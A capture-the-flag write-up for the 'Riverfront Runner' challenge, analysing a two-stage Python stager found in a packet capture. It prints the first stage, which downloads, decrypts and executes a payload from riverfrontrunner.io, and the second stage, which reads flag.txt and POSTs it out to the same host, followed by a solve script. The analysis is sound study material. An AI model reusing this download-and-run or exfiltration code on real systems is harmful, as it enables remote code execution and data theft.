# Riverfront Runner
The challenge comes with 2 files:
1. `capture.pcapng`
2. `update_game.py`

Below is the contents of `update_game.py`:

```python
#!/usr/bin/python3

import os
import base64
import random
import requests
import subprocess

def clocktower(v: bytearray) -> bytearray:
    random.seed(1337)
    v = base64.b64decode(v)
    y = bytearray(len(v))
    for i in range(len(v)):
        y[i] = (v[i] ^ random.randint(0, 255)) % 256
    return y

if __name__ == '__main__':
    with open("riverfront_runner", "wb") as x: x.write(clocktower(bytearray(requests.get("http://riverfrontrunner.io/download_game").text, "utf-8")))
    os.chmod("./riverfront_runner", 0o700)
    subprocess.run(["./riverfront_runner"])
```

This script does a few notable things:
1. Make an HTTP get request to `http://riverfrontrunner.io/download_game`
2. Get the contents of the response and construct a bytearray out of it
3. Decrypt the contents of the response using the `clocktower` function
4. Save the decrypted result to a file `riverfront_runner`
5. Make `riverfront_runner` executable
6. Execute the file

This is an example of what's known as a `stager`. Malware will commonly request what's known as a "second stage payload" from a remote server. The remote server for a "stager" is commonly referred to as a "staging server". 

Attempting to connect to this domain and download the file yields no results. This is where the `capture.pcapng` file comes into play. This file is a wireshark packet capture of all outbound and inbound packets, commonly referred to as a "packet dump". Inspecting the results of this shows a successful connection to the staging server found earlier. Right clicking on the HTTP packet and clicking "Follow">"HTTP Stream" reveals the base64 encoded payload returned by the server:

```base64
mHWFscvv5wrTWfa8WMamofE6vjaCEyfPmPNGUHdKtHRlbg1Y4QuV1CbIvAZyq1lWN3SNhn6NlPHjUzd7JNVbaIjsayOoxjWv5i1snt6hRhnHjAQPNZi6r6E+AqDDB7A30Md1fRCw7tKr21vq2+KgMPkcpFmZYNYCrNb5Z3G4EIZbDuh7gla8iK0UbmSf+WwjJsBan49ucVVgSkM868zvvYB1+okUNFBz/AIiFldReblUFPxU9IiKnREFTAIs1quzb24aexKn6/xndf2wwrQzhSY8DTuf/63rz3h0nzAFSrROXzG7FUAcK/c69bxZwf4yjZKLPZGjThQtP+3rM+x4NOPJU/+MMCfLmZ4wamoXVKgILDqn+NfUeMUzWdGpC6/Xo20XEREpEDY8PAG+H75GAKqkulsUMJgMfA9WoZa8x6Ii57nHwUnspWiME020jdHdM61ll0BJ5rBFiLmRJLqntDRJ8fYw9eTuU0F9a7ihJ087o8Kqe7VfqrWeJxZ3DDoGGCIzZWTUK90Y6vTB6bjYNX6vQfGxo1qWRQNnAqnpw+bFdgNj59KSYeECkaUQ0WByE+ab4oEnJdOZrGIKmDyQ/ut9g+ikxo75cyvaEOuPEVNb2us3hF7dT4q4fj0ZDhQSq6dCdFcoAXHHj21bdtQ2yKaAietQgfkHQGIS6qQFMwAoOEQzkKAP
```

Using the `clocktower` function from the `update_game.py` script on this content reveals the 2nd stage payload is another python script:


```python
#!/usr/bin/python3

import random
import base64
import requests
import subprocess
import os

def carrossel(v: bytearray) -> bytearray:
    random.seed(7331)
    y = bytearray(v)
    for i in range(len(v)):
        z = random.randint(0, len(v)-1)
        x = y[i]
        y[i] = y[z]
        y[z] = x
    return base64.b64encode(y)

os.remove("./riverfront_runner")
requests.post("http://riverfrontrunner.io/rate_game", carrossel(bytearray(subprocess.run(['cat', './flag.txt'], capture_output=True, check=True).stdout)))
```

This payload is similar to the first stage, but it's in reverse order:
1. Run the command `cat ./flag.txt`
2. Get the output of that command as a bytearray
3. Encrypt the contents using the `carrossel` function.
4. Make an HTTP post request to `http://riverfrontrunner.io/rate_game` with the body containing the encrypted flag

Using the same strategy as earlier to dump the request to `http://riverfrontrunner.io/rate_game` shows the encrypted flag:

```base64
XzAxZzNfX0hzX2xzYTNfQX0wRmg2a3J0MXA6M2Focm5hdWcwQ3N1cnJ3X18pcUFTSExAaF97
```

The carrossel function is what's known as a "deterministic transposition cipher" which is a cipher that shuffles the positions of the bytes (or characters) in the plaintext without changing their actual values. The state used to shuffle the bytes is known because it comes from a PRNG (Pseudo Random Number Generator) that's seeded with a constant value `7331`. Because the state used to shuffle the characters is known, this can be used to reverse the shuffling. Below is a python function to accomplish this:

```python
def reverse_carrossel(v: bytearray) -> bytearray:
    random.seed(7331)
    y = bytearray(base64.b64decode(v))
    s = []
    for i in range(len(y)):
        s.append(random.randint(0, len(y)-1))
    

    for i in range(len(y)-1, -1, -1):
        z = s[i]
        x = y[i]
        y[i] = y[z]
        y[z] = x
    return y
```

Now that both stages are complete, below is the full script to solve:

```python
import random
import base64

def clocktower(v: bytearray) -> bytearray:
    random.seed(1337)
    v = base64.b64decode(v)
    y = bytearray(len(v))
    for i in range(len(v)):
        y[i] = (v[i] ^ random.randint(0, 255)) % 256
    return y

def reverse_carrossel(v: bytearray) -> bytearray:
    random.seed(7331)
    y = bytearray(base64.b64decode(v))
    s = []
    for i in range(len(y)):
        s.append(random.randint(0, len(y)-1))
    

    for i in range(len(y)-1, -1, -1):
        z = s[i]
        x = y[i]
        y[i] = y[z]
        y[z] = x
    return y

# extracted response from the GET request to `/download_game`.
first_stage = b"mHWFscvv5wrTWfa8WMamofE6vjaCEyfPmPNGUHdKtHRlbg1Y4QuV1CbIvAZyq1lWN3SNhn6NlPHjUzd7JNVbaIjsayOoxjWv5i1snt6hRhnHjAQPNZi6r6E+AqDDB7A30Md1fRCw7tKr21vq2+KgMPkcpFmZYNYCrNb5Z3G4EIZbDuh7gla8iK0UbmSf+WwjJsBan49ucVVgSkM868zvvYB1+okUNFBz/AIiFldReblUFPxU9IiKnREFTAIs1quzb24aexKn6/xndf2wwrQzhSY8DTuf/63rz3h0nzAFSrROXzG7FUAcK/c69bxZwf4yjZKLPZGjThQtP+3rM+x4NOPJU/+MMCfLmZ4wamoXVKgILDqn+NfUeMUzWdGpC6/Xo20XEREpEDY8PAG+H75GAKqkulsUMJgMfA9WoZa8x6Ii57nHwUnspWiME020jdHdM61ll0BJ5rBFiLmRJLqntDRJ8fYw9eTuU0F9a7ihJ087o8Kqe7VfqrWeJxZ3DDoGGCIzZWTUK90Y6vTB6bjYNX6vQfGxo1qWRQNnAqnpw+bFdgNj59KSYeECkaUQ0WByE+ab4oEnJdOZrGIKmDyQ/ut9g+ikxo75cyvaEOuPEVNb2us3hF7dT4q4fj0ZDhQSq6dCdFcoAXHHj21bdtQ2yKaAietQgfkHQGIS6qQFMwAoOEQzkKAP"

dec = clocktower(first_stage)

with open("./riverfront_runner", "wb") as a:
    a.write(dec)
    
print("saved to riverfront_runner")

# extracted request from the POST request to `/rate_game`.
flag_mangled = b"XzAxZzNfX0hzX2xzYTNfQX0wRmg2a3J0MXA6M2Focm5hdWcwQ3N1cnJ3X18pcUFTSExAaF97"
    
flag = reverse_carrossel(flag_mangled)
print("FLAG:", str(flag, "utf-8"))
```

**Flag**: `SC6{sup3r_L0ng_Fl@g_s0_1t_r3qu1r3s_w0rk_:)_haHahAHahA}`